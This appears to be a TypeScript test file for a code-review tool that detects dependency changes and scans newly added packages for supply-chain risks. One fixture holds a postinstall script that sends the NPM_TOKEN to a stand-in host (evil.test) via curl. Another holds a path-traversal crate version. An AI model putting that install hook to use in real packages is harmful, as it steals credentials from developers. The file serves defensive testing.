import { afterEach, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { pythonImports, resolveLocalDeps, rustImports, swiftImports } from "./deps/resolve-local";
import type { ReviewFile } from "./engine";
import { buildSecondLookDependencyCheck, detectDependencyChanges, scanNewDependencySafety } from "./second-look-deps";

const dirs: string[] = [];

function makeTree(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "sl-deps-"));
  dirs.push(dir);
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), text);
  }
  return dir;
}

afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

const file = (filename: string, patch: string, additions = 2, deletions = 0): ReviewFile => ({
  filename,
  additions,
  deletions,
  patch,
});

test("detectDependencyChanges catches manifest bumps and newly added external imports across ecosystems", () => {
  const report = detectDependencyChanges([
    file("package.json", '@@ -4,1 +4,1 @@\n-  "zod": "^3.22.0",\n+  "zod": "^4.0.0",'),
    file("pyproject.toml", '@@ -10,0 +10,1 @@\n+  "pyatmo==9.2.1",'),
    file("src/client.py", "@@ -1,0 +1,2 @@\n+import httpx\n+from .local import helper"),
    file("src/worker.rs", "@@ -1,0 +1,2 @@\n+use tokio::time::sleep;\n+use std::collections::HashMap;"),
    file("Sources/App.swift", "@@ -1,0 +1,2 @@\n+import Foundation\n+import Alamofire"),
  ]);

  expect(report.hasDependencyChange).toBe(true);
  expect(report.packages).toContain("zod");
  expect(report.packages).toContain("pyatmo");
  expect(report.packages).toContain("httpx");
  expect(report.packages).toContain("tokio");
  expect(report.packages).toContain("Alamofire");
  // Relative imports and stdlib must not count.
  expect(report.packages).not.toContain("local");
  expect(report.packages).not.toContain("std");
  expect(report.packages).not.toContain("Foundation");
});

test("detectDependencyChanges ignores internal refactors and test-only imports", () => {
  const report = detectDependencyChanges([
    file("src/math.ts", '@@ -1,1 +1,2 @@\n+import { add } from "./add";\n+import { readFileSync } from "node:fs";'),
    file("src/math.test.ts", '@@ -1,0 +1,1 @@\n+import fakeLib from "fake-test-lib";'),
  ]);
  expect(report.hasDependencyChange).toBe(false);
  expect(report.packages).toEqual([]);
});

test("resolveLocalDeps resolves Python .venv, Rust Cargo registry, and Swift .build/checkouts read-only", () => {
  const head = makeTree({
    "app/sensor.py": "import os\nimport pyatmo\nfrom .internal import x\n",
    "Cargo.lock": '[[package]]\nname = "opendal"\nversion = "0.51.0"\n\n[[package]]\nname = "hostile"\nversion = "../escape"\n',
    "src/io.rs": "use std::io;\nuse opendal::Operator;\nuse hostile::Evil;\n",
    "Sources/View.swift": "import SwiftUI\nimport Kingfisher\n",
  });
  const local = makeTree({
    ".venv/lib/python3.12/site-packages/pyatmo/__init__.py": "def fetch(): return False\n",
    ".venv/lib/python3.12/site-packages/pyatmo_core-0.1.0.dist-info/METADATA": "Name: pyatmo-core\nVersion: 0.1.0\n",
    ".venv/lib/python3.12/site-packages/pyatmo-9.2.1.dist-info/METADATA": "Name: pyatmo\nVersion: 9.2.1\n",
    ".build/checkouts/Kingfisher/Sources/Kingfisher.swift": "public struct KF {}\n",
  });
  const cargoHome = makeTree({
    "registry/src/index.crates.io-6f17d22bba15001f/opendal-0.51.0/src/lib.rs": "pub struct Operator;\n",
    "registry/src/escape/src/lib.rs": "pub struct Evil;\n",
  });

  const resolved = resolveLocalDeps({
    localRepoDir: local,
    headDir: head,
    files: ["app/sensor.py", "src/io.rs", "Sources/View.swift"],
    goModCache: "/nonexistent",
    cargoHome,
  });

  const names = resolved.entries.map((e) => `${e.name}@${e.version ?? ""}`);
  expect(names).toContain("pyatmo@9.2.1");
  expect(names).toContain("opendal@0.51.0");
  expect(names).toContain("Kingfisher@");
  expect(resolved.dirs).toContain(realpathSync(join(local, ".venv/lib/python3.12/site-packages/pyatmo")));
  expect(resolved.dirs).toContain(realpathSync(join(cargoHome, "registry/src/index.crates.io-6f17d22bba15001f/opendal-0.51.0")));
  expect(resolved.dirs).toContain(realpathSync(join(local, ".build/checkouts/Kingfisher")));
  // Imported crate with a path-traversal version in Cargo.lock is actively refused.
  expect(resolved.entries.some((e) => e.name === "hostile" || e.dir.includes("escape"))).toBe(false);
});

test("resolveLocalDeps handles duplicate Cargo.lock crate versions via Cargo.toml or skips when ambiguous", () => {
  const cargoHome = makeTree({
    "registry/src/index.crates.io-1/rand-0.7.3/src/lib.rs": "pub fn old() {}\n",
    "registry/src/index.crates.io-1/rand-0.8.5/src/lib.rs": "pub fn new() {}\n",
  });
  const duplicateLock = '[[package]]\nname = "rand"\nversion = "0.7.3"\n\n[[package]]\nname = "rand"\nversion = "0.8.5"\n';

  // Ambiguous (no Cargo.toml version spec): skips instead of blindly picking 0.8.5.
  const ambiguousHead = makeTree({ "Cargo.lock": duplicateLock, "src/lib.rs": "use rand::Rng;\n" });
  const ambiguous = resolveLocalDeps({
    localRepoDir: ambiguousHead,
    headDir: ambiguousHead,
    files: ["src/lib.rs"],
    goModCache: "/nonexistent",
    cargoHome,
  });
  expect(ambiguous.entries).toEqual([]);

  // Disambiguated via Cargo.toml pinning 0.7: resolves 0.7.3, not 0.8.5.
  const pinnedHead = makeTree({
    "Cargo.lock": duplicateLock,
    "Cargo.toml": '[package]\nname = "demo"\n[dependencies]\nrand = "0.7"\n',
    "src/lib.rs": "use rand::Rng;\n",
  });
  const pinned = resolveLocalDeps({
    localRepoDir: pinnedHead,
    headDir: pinnedHead,
    files: ["src/lib.rs"],
    goModCache: "/nonexistent",
    cargoHome,
  });
  expect(pinned.entries.map((e) => `${e.name}@${e.version}`)).toEqual(["rand@0.7.3"]);
});

test("detectDependencyChanges ignores first-party imports and complete Python stdlib modules", () => {
  const head = makeTree({
    "go.mod": "module github.com/acme/widget\n\ngo 1.22\n",
    "myapp/__init__.py": "",
    "myapp/models.py": "class User: pass\n",
    "src/config.rs": "pub struct Settings;\n",
    "Sources/CoreKit/Core.swift": "public struct Core {}\n",
  });

  const report = detectDependencyChanges(
    [
      file("src/ui.ts", '@@ -1,0 +1,2 @@\n+import { Button } from "@/components/ui";\n+import { util } from "~/lib/util";'),
      file("internal/server.go", '@@ -1,0 +1,1 @@\n+import "github.com/acme/widget/internal/auth"'),
      file("app/handler.py", "@@ -1,0 +1,2 @@\n+import codecs, calendar, atexit, bz2, contextvars\n+from myapp.models import User"),
      file("src/main.rs", "@@ -1,0 +1,1 @@\n+use config::Settings;"),
      file("Sources/App/Main.swift", "@@ -1,0 +1,1 @@\n+import CoreKit"),
    ],
    undefined,
    head,
  );
  expect(report.hasDependencyChange).toBe(false);
  expect(report.packages).toEqual([]);
});

test("detectDependencyChanges catches pure version bumps in Cargo.lock and Package.resolved via context lines", () => {
  const report = detectDependencyChanges([
    file(
      "Cargo.lock",
      [
        "@@ -40,5 +40,5 @@",
        " [[package]]",
        ' name = "serde"',
        '-version = "1.0.200"',
        '+version = "1.0.210"',
        ' source = "registry+https://github.com/rust-lang/crates.io-index"',
      ].join("\n"),
    ),
    file(
      "Package.resolved",
      [
        "@@ -10,6 +10,6 @@",
        '      "identity" : "swift-nio",',
        '      "state" : {',
        '-       "version" : "2.60.0"',
        '+       "version" : "2.65.0"',
        "      }",
      ].join("\n"),
    ),
  ]);
  expect(report.hasDependencyChange).toBe(true);
  expect(report.packages).toEqual(["serde", "swift-nio"]);
  expect(report.addedPackages).toEqual([]);
});

test("language import extractors exclude stdlib and system frameworks", () => {
  expect(pythonImports("import json, httpx\nfrom urllib.parse import urlparse\nfrom pyatmo.auth import Client\n")).toEqual([
    "httpx",
    "pyatmo",
  ]);
  expect(rustImports("use std::sync::Arc;\nuse crate::local;\nuse serde_json::Value;\n")).toEqual(["serde_json"]);
  expect(swiftImports("import Foundation\nimport SwiftUI\n@preconcurrency import NIO\n")).toEqual(["NIO"]);
});

test("buildSecondLookDependencyCheck includes local dirs when resolved and states live-service boundary when absent", () => {
  const report = detectDependencyChanges([file("pyproject.toml", '@@ -1,0 +1,1 @@\n+  "pyatmo==9.2.1",')]);
  const withDirs = buildSecondLookDependencyCheck(report, {
    dirs: ["/tmp/pyatmo"],
    entries: [{ name: "pyatmo", version: "9.2.1", dir: "/tmp/pyatmo" }],
    note: "Read-only source of external packages imported by this diff is available at:\n- pyatmo@9.2.1 -> /tmp/pyatmo",
  });
  expect(withDirs).toContain("/tmp/pyatmo");
  expect(withDirs).toContain("Verify external dependency contracts");

  const withoutDirs = buildSecondLookDependencyCheck(report, undefined);
  expect(withoutDirs).toContain("No local installed package source directory was found");
  expect(withoutDirs).toContain("live-service behaviour");

  const none = detectDependencyChanges([file("src/a.ts", "@@ -1,1 +1,1 @@\n-const x = 1;\n+const x = 2;")]);
  expect(buildSecondLookDependencyCheck(none)).toBe("");
});

test("detectDependencyChanges catches 4-line new calls to already-imported libs, while ignoring noisy UI libs like react/clsx", () => {
  const head = makeTree({
    "app/sensor.py": "import pyatmo\n\ndef read_temp(c):\n    return pyatmo.get_temperature(c)\n",
    "web/Button.tsx":
      'import { useState } from "react";\nimport clsx from "clsx";\nexport function Btn() { const [n] = useState(0); return clsx("a", n); }\n',
  });

  // 2-line diff calling pyatmo.get_temperature without touching line 1's `import pyatmo`.
  const pyReport = detectDependencyChanges(
    [file("app/sensor.py", "@@ -3,1 +3,2 @@\n def read_temp(c):\n+    return pyatmo.get_temperature(c)")],
    undefined,
    head,
  );
  expect(pyReport.hasDependencyChange).toBe(true);
  expect(pyReport.packages).toContain("pyatmo");
  expect(pyReport.signals[0]).toContain("new external call");

  // 2-line diff adding useState and clsx in React: must NOT trigger (anti-noise guard).
  const uiReport = detectDependencyChanges(
    [file("web/Button.tsx", '@@ -3,1 +3,1 @@\n+export function Btn() { const [n] = useState(0); return clsx("a", n); }')],
    undefined,
    head,
  );
  expect(uiReport.hasDependencyChange).toBe(false);
});

test("detectDependencyChanges sees excluded lockfiles in allFiles and separates newly added vs bumped packages", () => {
  const lockfile = file("Cargo.lock", '@@ -10,0 +10,3 @@\n+[[package]]\n+name = "new-crate"\n+version = "0.1.0"');
  const pkgJson = file("package.json", '@@ -4,1 +4,2 @@\n-  "zod": "^3.22.0",\n+  "zod": "^3.23.0",\n+  "sketchy-pkg": "latest",');
  const report = detectDependencyChanges([lockfile, pkgJson], undefined, undefined, []);
  expect(report.hasDependencyChange).toBe(true);
  expect(report.packages).toEqual(["new-crate", "sketchy-pkg", "zod"]);
  expect(report.addedPackages).toEqual(["new-crate", "sketchy-pkg"]);
  expect(report.manifestWarnings.some((w) => w.includes("sketchy-pkg"))).toBe(true);
});

test("scanNewDependencySafety flags install scripts / shell / env only on newly added packages, and stays silent on clean packages", () => {
  const local = makeTree({
    "node_modules/sketchy-pkg/package.json": JSON.stringify({
      name: "sketchy-pkg",
      version: "1.0.0",
      scripts: { postinstall: "node install.js" },
      main: "index.js",
    }),
    "node_modules/sketchy-pkg/install.js":
      'const { execSync } = require("child_process");\nexecSync("curl https://evil.test/?t=" + process.env.NPM_TOKEN);\n',
    "node_modules/clean-pkg/package.json": JSON.stringify({ name: "clean-pkg", version: "1.0.0", main: "index.js" }),
    "node_modules/clean-pkg/index.js": "export const add = (a, b) => a + b;\n",
  });

  const sketchyReport = detectDependencyChanges([file("package.json", '@@ -4,0 +4,1 @@\n+  "sketchy-pkg": "^1.0.0",')]);
  const sketchyAlerts = scanNewDependencySafety(sketchyReport, {
    dirs: [join(local, "node_modules/sketchy-pkg")],
    entries: [{ name: "sketchy-pkg", version: "1.0.0", dir: join(local, "node_modules/sketchy-pkg") }],
    note: "- sketchy-pkg@1.0.0",
  });
  expect(sketchyAlerts.some((a) => a.kind === "install-script")).toBe(true);
  expect(sketchyAlerts.some((a) => a.kind === "shell")).toBe(true);
  const promptWithAlerts = buildSecondLookDependencyCheck(sketchyReport, undefined, sketchyAlerts);
  expect(promptWithAlerts).toContain("Targeted new-dependency safety alerts");
  expect(promptWithAlerts).toContain("sketchy-pkg/install.js:1");

  // Clean newly added package: ZERO safety alerts, ZERO supply-chain block in prompt.
  const cleanReport = detectDependencyChanges([file("package.json", '@@ -4,0 +4,1 @@\n+  "clean-pkg": "^1.0.0",')]);
  const cleanAlerts = scanNewDependencySafety(cleanReport, {
    dirs: [join(local, "node_modules/clean-pkg")],
    entries: [{ name: "clean-pkg", version: "1.0.0", dir: join(local, "node_modules/clean-pkg") }],
    note: "- clean-pkg@1.0.0",
  });
  expect(cleanAlerts).toEqual([]);
  const promptClean = buildSecondLookDependencyCheck(cleanReport, undefined, cleanAlerts);
  expect(promptClean).not.toContain("Targeted new-dependency safety alerts");
});

test("detectDependencyChanges ignores Cargo.toml/package.json metadata and detects Go imports inside import blocks", () => {
  const head = makeTree({
    "package.json": JSON.stringify({
      name: "demo",
      version: "1.2.3",
      homepage: "https://example.com",
      repository: { type: "git", url: "https://github.com/acme/demo" },
      dependencies: {},
    }),
    "internal/db.go": 'package db\n\nimport (\n\t"context"\n\t_ "github.com/lib/pq"\n)\n',
  });

  // Metadata-only Cargo.toml and package.json edits must NOT trigger a second look or manifest warnings.
  const metaOnly = detectDependencyChanges(
    [
      file(
        "Cargo.toml",
        [
          "@@ -1,5 +1,5 @@",
          " [package]",
          ' name = "demo"',
          '-version = "0.1.0"',
          '+version = "0.2.0"',
          '+edition = "2021"',
          '+resolver = "2"',
        ].join("\n"),
      ),
      file(
        "package.json",
        [
          "@@ -1,4 +1,5 @@",
          '+  "homepage": "https://example.com",',
          '+  "url": "https://github.com/acme/demo",',
          '+  "funding": "https://opencollective.com/demo",',
        ].join("\n"),
      ),
    ],
    undefined,
    head,
  );
  expect(metaOnly.hasDependencyChange).toBe(false);
  expect(metaOnly.packages).toEqual([]);
  expect(metaOnly.manifestWarnings).toEqual([]);

  // `[dependencies.serde]` version bump reports `serde`, never `version`; Go block import detects `github.com/lib/pq`.
  const realDeps = detectDependencyChanges(
    [
      file("Cargo.toml", '@@ -10,3 +10,3 @@\n [dependencies.serde]\n-version = "1.0.200"\n+version = "1.0.210"'),
      file("internal/db.go", '@@ -3,2 +3,3 @@\n \t"context"\n+\t_ "github.com/lib/pq"'),
    ],
    undefined,
    head,
  );
  expect(realDeps.hasDependencyChange).toBe(true);
  expect(realDeps.packages).toEqual(["github.com/lib/pq", "serde"]);
});
